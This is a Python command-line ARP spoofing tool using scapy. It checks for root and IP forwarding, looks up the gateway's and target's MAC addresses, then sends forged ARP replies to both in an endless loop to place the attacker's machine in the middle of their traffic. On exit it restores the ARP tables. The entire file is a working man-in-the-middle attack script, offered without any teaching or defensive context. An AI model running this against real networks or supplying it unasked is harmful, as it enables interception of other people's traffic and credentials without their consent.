#!/usr/bin/env python3

# Before using check this -> iptables --policy FORWARD ACCEPT
# File /proc/sys/net/ipv4/ip_forward must be set to 1

import argparse
import ipaddress
import os
import subprocess
import time

import scapy.all as scapy
from termcolor import colored

def getArguments():
    parser = argparse.ArgumentParser(description='ARP Spoofer')

    parser.add_argument('-t', '--target', help='Target address', type=str)
    parser.add_argument('-i', '--interface', help='Interface to use', type=str)

    return parser.parse_args()

def isIpForwardingEnabled():
    with open("/proc/sys/net/ipv4/ip_forward") as f:
        return f.read().strip() == "1"

def getForwardPolicy():
    try:
        output = subprocess.check_output(["iptables", "-S", "FORWARD"]).decode()
    except FileNotFoundError:
        print(colored("[!] 'iptables' command not found on this system", "red"))
        exit(1)
    except subprocess.CalledProcessError:
        print(colored("[!] Failed to read iptables FORWARD policy (check privileges)", "red"))
        exit(1)

    for line in output.splitlines():
        if line.startswith("-P"):
            return line.split()[-1] != "ACCEPT"
    return None

def getMacByInterface(iface):
    with open(f"/sys/class/net/{iface}/address") as f:
        return f.read().strip()

def getDefaultGateway():
    try:
        output = subprocess.check_output(["ip", "route", "show", "default"]).decode()
        return output.split()[2]
    except subprocess.CalledProcessError:
        print(colored("[!] Failed to query the routing table", "red"))
        exit(1)
    except IndexError:
        print(colored("[!] No default gateway configured on this system", "red"))
        exit(1)

def getMacAdress(target, interface):
    arpRequest = scapy.ARP(pdst=target)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    packet = broadcast / arpRequest
    answered = scapy.srp(packet, timeout=2, iface=interface,verbose=False)[0]
    if answered:
        return answered[0][1].hwsrc
    return None

def parseTarget(str):
    try:
        ip = ipaddress.ip_address(str)
        return [ip]

    except ValueError:
        try:
            network = ipaddress.ip_network(str, strict=False)
            return list(network.hosts())
        except ValueError:
            print(colored("[!] Invalid IP adress or network", "red"))
            exit(1)

def spoof(target, spoofIp, senderMacAdress, targetMacAdress, interface):
    ether = scapy.Ether(dst=targetMacAdress, src=senderMacAdress)
    arp = scapy.ARP(op=2, psrc=str(spoofIp), pdst=str(target), hwsrc=senderMacAdress, hwdst=targetMacAdress)
    scapy.sendp(ether / arp, iface=interface, verbose=False)

def main():
    if os.geteuid() != 0:
        print(colored("[!] This script must be run as root (sudo)", "red"))
        exit(1)

    args = getArguments()

    if not args.target:
        print(colored("[!] Target is required", "red"))
        exit(1)

    if not args.interface:
        print(colored("[!] Interface is required", "red"))
        exit(1)

    target = str(parseTarget(args.target)[0])

    if not isIpForwardingEnabled():
        print(colored("[!] IP Forwarding is disabled", "red"))
        print(colored("[!] File /proc/sys/net/ipv4/ip_forward must be set to 1", "red"))
        exit(1)

    if getForwardPolicy():
        print(colored("[!] Forward policy is disabled", "red"))
        print(colored("[!] Use: iptables --policy FORWARD ACCEPT", "red"))
        exit(1)

    print(colored("[*] IP Forwarding is enabled", "blue"))

    defGateway = getDefaultGateway()
    defGatewayMac = getMacAdress(defGateway, args.interface)
    targetMac = getMacAdress(target, args.interface)
    ownMac = getMacByInterface(args.interface)

    if not defGatewayMac:
        print(colored(f"[!] No ARP reply from gateway {defGateway} — host unreachable or timed out", "red"))
        exit(1)

    if not targetMac:
        print(colored(f"[!] No ARP reply from target {target} — host unreachable or timed out", "red"))
        exit(1)

    print(colored(f"[*] Obtained default gateway ip and mac address | IP: {defGateway} | MAC: {defGatewayMac} ", "blue"))
    print(colored(f"[*] Obtained target mac address | MAC: {targetMac} ", "blue"))

    try:
        while True:
                spoof(target, defGateway, ownMac, targetMac, args.interface)
                spoof(defGateway, target ,ownMac, defGatewayMac, args.interface)
                time.sleep(2)

    except KeyboardInterrupt:
        print(colored("[*] Restoring target default configurations", "yellow"))
        for i in range(5):
            spoof(target, defGateway, defGatewayMac, targetMac, args.interface)
            spoof(defGateway, target, targetMac, defGatewayMac, args.interface)
        print(colored("[*] Exiting spoofer", "yellow"))

if __name__ == "__main__":
    main()
